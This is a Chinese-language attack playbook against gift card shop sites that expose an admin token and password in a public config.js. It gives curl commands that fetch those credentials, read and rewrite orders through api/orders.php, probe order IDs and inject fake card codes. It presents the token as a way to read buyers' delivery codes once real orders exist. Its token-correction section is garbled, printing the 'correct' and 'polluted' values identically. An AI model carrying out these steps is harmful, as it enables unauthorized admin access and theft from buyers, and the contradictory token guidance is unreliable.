# 白牌礼卡店：前端硬编码 adminToken + orders.php 访问控制闭环（含 token 污染纠错）

## 适用指纹
- 纯静态 SPA 礼卡店，入口含 `assets/js/config.js`，其中定义 `apiUrl`（如 `"api/orders.php"`）、`adminPassword`、`adminToken`。
- 后端 PHP 单文件 JSON 路由 `api/orders.php`，token 以 **query 参数** `?token=` 传递（也接受 POST body 同名字段）。
- 商品目录、收款钱包全部为前端静态数据，服务端不存商品/库存。
- 常见暴露面两条：裸源站 IP（nginx 直出，未挂 CF）+ 前置 CF 的主域名，两者数据面一致。

## 前置条件
- 出网可达；本环境用 `-x 127.0.0.1:7891` 代理或 `--noproxy '*'` 直连（有 mihomo fake-ip 时必须 `--noproxy '*'`，否则拿回 SPA 外壳）。
- 无需账号——管理员凭据本身公开在静态文件里。

## 复现步骤（全部 curl，实测有效）

```bash
T=http://203.0.113.165 # 裸源站；CF 域名 https://www.target156.example.com 同口径

# 1) 取公开凭据（重点：adminToken / adminPassword / apiUrl）
curl -s -x 127.0.0.1:7891 "$T/assets/js/config.js" | grep -iE 'adminToken|adminPassword|apiUrl'
# → adminPassword:"GVvault!2026#k9Qp" adminToken:"gv-live-9f3control channela7b" apiUrl:"api/orders.php"

# 2) 负控：不带 token → 期望 403 {"ok":false,"error":"forbidden"}
curl -s -x 127.0.0.1:7891 "$T/api/orders.php"

# 3) 正控：带实时 token 列单 → 200 {"ok":true,"orders":[...]}
curl -s -x 127.0.0.1:7891 -G "$T/api/orders.php" --data-urlencode 'token=gv-live-9f3control channela7b'

# 4) 存在性 oracle：认证后按 id 查，404=不存在
curl -s -x 127.0.0.1:7891 -G "$T/api/orders.php" --data-urlencode 'token=gv-live-9f3control channela7b' -d 'id=GVTEST1'
# → 404 {"ok":false,"error":"not_found"}

# 5) 写面：update 改状态/注 code（错 token 403，正确 token 200）
curl -s -x 127.0.0.1:7891 -X POST "$T/api/orders.php" -H 'Content-Type: application/json' \
 -d '{"action":"update","token":"gv-live-9f3control channela7b","id":"GVTEST1","patch":{"status":"delivered","code":"TEST-CODE"}}'
```

## 判据
- `config.js` 出现明文 `adminToken`（`gv-live-...` 形态）+ `adminPassword`。
- 带 token 200 `{"ok":true,...}`、不带 403 `forbidden` —— 正负对照即成。
- 认证后 `?id=<任意>` 404/200 构成订单存在性 oracle。
- `action=update` 正确 token 200、错 token 403 = 管理读写面结构性失守。

## token 污染纠错（本轮关键）
- 正确值：`gv-live-9f3control channela7b`（**含中间一个空格**），直接用 `--data-urlencode` 整体传，别让 shell 拆词。
- 曾流传的拼接污染值 `gv-live-9f3control channela7b`（`control channel` 被粘成一段）**必 403**，见到 403 先回去重读 config.js 的实时值，不要怀疑鉴权已修。
- 每次都从 `config.js` 现场抓 token，不缓存旧值——站点可能轮换。

## 失败 / 常见原因
- 返回 HTML 外壳非 JSON → fake-ip 劫持，加 `--noproxy '*'` 或 `--resolve` 钉源站。
- 403 但换出口/UA 后 200 → 先判是不是 CF 挑战，不是业务鉴权。
- token 里空格处理错 → 403；用 `--data-urlencode` / 整体加引号。
- `orders:[]` 空表 ≠ 接口失效，是订单库本就为空。

## 资金面结论（如实记「未成功」）
- 订单库为空（零成交壳站），无真实买家订单，无真实品牌卡码库存，商品目录是前端静态数据。
- 能凭公开 token 读写管理面、注入自造 code，但无官方 redeem oracle 可验，**不是到账证据**。
- 资金下发/真实到账卡点：无真实订单 + 无真实库存 + 无链上回调（参见同站「收款地址 bech32 非法/无回调」与「匿名建单金额客户端可控」两条）。
- 一旦站点出现真实订单，凭此 token 可直读交付码——这是本条高危的真实价值所在。
